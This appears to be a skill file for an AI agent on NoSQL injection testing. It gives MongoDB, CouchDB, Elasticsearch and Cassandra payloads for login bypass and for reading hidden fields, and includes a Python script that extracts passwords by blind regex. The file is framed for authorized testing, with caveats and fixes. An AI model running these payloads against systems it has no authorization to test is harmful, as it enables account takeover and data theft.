---
name: nosql-injection
description: "NoSQL injection testing. Use when user input reaches a NoSQL query — JSON bodies/params with operators, login or search on MongoDB/CouchDB/Elasticsearch, or JS evaluated in $where."
metadata:
  user-invocable: "true"
---

# NoSQL Injection

## Start here

Use when a value may reach MongoDB or another document store: login, search, filter, sort, JSON bodies, GraphQL filters.
Signs: ids of 24 hex characters, _id, MongoError, CastError, E11000, a Node, Express or Python API.

Test (an operator where a text is expected)
1. Two ways to write it. Try both, and change the Content-Type with it:
   JSON   {"user":{"$ne":""},"pass":{"$ne":""}}
   form   user[$ne]=&pass[$ne]=        also in the address: ?q[$ne]=
2. Compare three values for one field, twice each:
   a wrong text "zz9"   {"$ne":"zz9"}   {"$eq":"zz9"}
   It is real when $ne gives more or lets you in, and $eq acts exactly like the wrong text. If $ne and $eq give the same
   new answer, that is only the app's way to fail on an object.
3. Login: a name you know with {"$ne":""} as the password. Use your own test account first. {"$ne":""} for both
   logs you in as the first user in the list: on a real program a stranger, so don't.
4. Read a hidden field letter by letter, on YOUR account: {"$regex":"^a"}, {"$regex":"^b"} ... Length: {"$regex":"^.{8}$"}.
   Script below.
5. Your text inside a string of JavaScript ($where): ' breaks it and \' doesn't. Then compare
   x' || '1'=='1   with   x' || '1'=='2     or    NAME' && '1'=='1   with   NAME' && '1'=='2
6. Filtered? {"\u0024ne":""} is the same key in JSON. The same key twice: the last one wins in most parsers, a check may
   look at the first. In a form name[$ne] instead of JSON.

Harm
- Never $ne, $gt or $regex in a request that deletes, updates or resets: it can hit every record.
- No sleep loop in $where: it runs once per document and holds up the database. Use true and false.
- $regex on a big collection is slow too: one request at a time.

Proof
- Logged in as your second account without its password, or one field of it read that no answer shows. One is enough.
- Or the three values of step 2 with their different results, twice.

Do not report
- A 500 or 400 with CastError, "must be a string" or [object Object]: the type was checked, the operator did not run.
- A 200 alone. {"$ne":""} that finds the same as an empty search.
- More results of things that everybody may see: what is hidden must come out.

## Reference

### MongoDB

```json
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$in":["admin","root"]},"password":{"$ne":""}}
{"username":{"$eq":"admin"},"password":{"$regex":"^mdp"}}
```

`$where` runs JavaScript per document. It stands at the top of a query, not inside a field, and can be switched off
(`security.javascriptEnabled: false`), so an error about it says nothing about the other operators:

```json
{"username":"admin","$where":"this.password[0]=='m'"}
{"username":"admin","$where":"this.password.length==8"}
{"username":"admin","$where":"throw new Error('V'+this.password)"}
```

The last one puts the value into the error, if the app shows database errors.

In a pipeline, or behind `$expr` (MongoDB 4.4 and later):

```json
{"$expr":{"$function":{"body":"function(p){return p[0]=='m'}","args":["$password"],"lang":"js"}}}
```

If you control a whole stage of an aggregation, `$lookup` and `$unionWith` read other collections.

### CouchDB / Cloudant (Mango)

```json
{"selector":{"_id":{"$gt":null}},"limit":1}
{"selector":{"name":"YOURS","password":{"$regex":"^a"}}}
```

### Elasticsearch (query_string, the Lucene syntax)

```
q=x OR _exists_:password        a field the page doesn't show
q=x) OR (role:admin             your text stands in brackets
q=password:a*                   more or fewer hits than password:b* = readable letter by letter
```

### Cassandra (CQL)

Looks like SQL but has no OR, no UNION and no 1=1. What is left is a comment that cuts the rest off: `admin' ALLOW FILTERING--`

### Blind script

```python
import re, requests, string
URL, NAME = "http://TARGET/login", "YOUR-SECOND-ACCOUNT"
def yes(rx):
    r = requests.post(URL, json={"username": NAME, "password": {"$regex": rx}}, timeout=15)
    return "Welcome" in r.text          # what only a hit shows
assert yes("^") and not yes("^\x01")    # the oracle works, else stop
got = ""
while not yes("^" + re.escape(got) + "$"):
    for c in string.ascii_letters + string.digits + string.punctuation:
        if yes("^" + re.escape(got + c)):
            got += c; print(got); break
    else:
        break
```

For a form body: `data={"username": NAME, "password[$regex]": rx}` in place of `json=`.

### Tools

- [NoSQLMap](https://github.com/codingo/NoSQLMap) (asks for its settings), Burp's NoSQLi Scanner extension.

### Fix to name in the report

- Cast to a string before the query, a schema that refuses objects, and JavaScript switched off in the database.

### References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection
- https://sensepost.com/blog/2025/nosql-error-based-injection/

## Also: Mongoose, allow-lists of stages, field names
- Mongoose populate with match from the user: $where runs JavaScript: CVE-2024-53900, CVE-2025-23061: 8.9.5, 7.8.4, 6.13.6.
- An allow-list that looks only at outer stages: [{"$facet":{"r":[{"$unionWith":{"coll":"users","pipeline":[{"$limit":1}]}}]}}]
- Unknown field names: {"$where":"Object.keys(this)[2].match('^a')"} on your own record.
